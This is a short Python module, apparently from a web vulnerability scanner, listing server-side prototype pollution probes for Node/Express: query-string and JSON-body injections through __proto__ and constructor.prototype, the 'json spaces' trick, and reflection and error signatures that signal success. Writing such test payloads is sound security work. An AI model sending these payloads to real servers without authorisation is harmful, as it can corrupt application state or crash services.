"""Server-side prototype pollution payloads and detection signals.

Black-box strategy: inject a unique marker through __proto__ / constructor
chains and watch for (a) the marker surfacing where it shouldn't, or (b) the
response changing shape (Node/Express JSON-spaces trick, 500s) — the classic
signals of a polluted Object.prototype.
"""

MARKER = "cybrientPP9f3a"

# Query-string style injections (sent as raw query params).
QUERY_KEYS = [
    "__proto__[{m}]",
    "__proto__.{m}",
    "constructor[prototype][{m}]",
    "constructor.prototype.{m}",
]

# JSON body injections (sent with Content-Type: application/json).
JSON_BODIES = [
    '{{"__proto__":{{"{m}":"polluted"}}}}',
    '{{"constructor":{{"prototype":{{"{m}":"polluted"}}}}}}',
    # The "json spaces" trick: if accepted, Express re-serializes with indent.
    '{{"__proto__":{{"json spaces":10}}}}',
]

# If the marker or 'polluted' comes back in a context we didn't put it in.
REFLECT_SIGNATURES = [
    MARKER.lower(),
    "polluted",
]

# Server errors that commonly follow a successful prototype pollution.
ERROR_SIGNATURES = [
    "maximum call stack",
    "cannot convert object to primitive",
    "cannot read properties of undefined",
    "is not a function",
    "prototype",
]
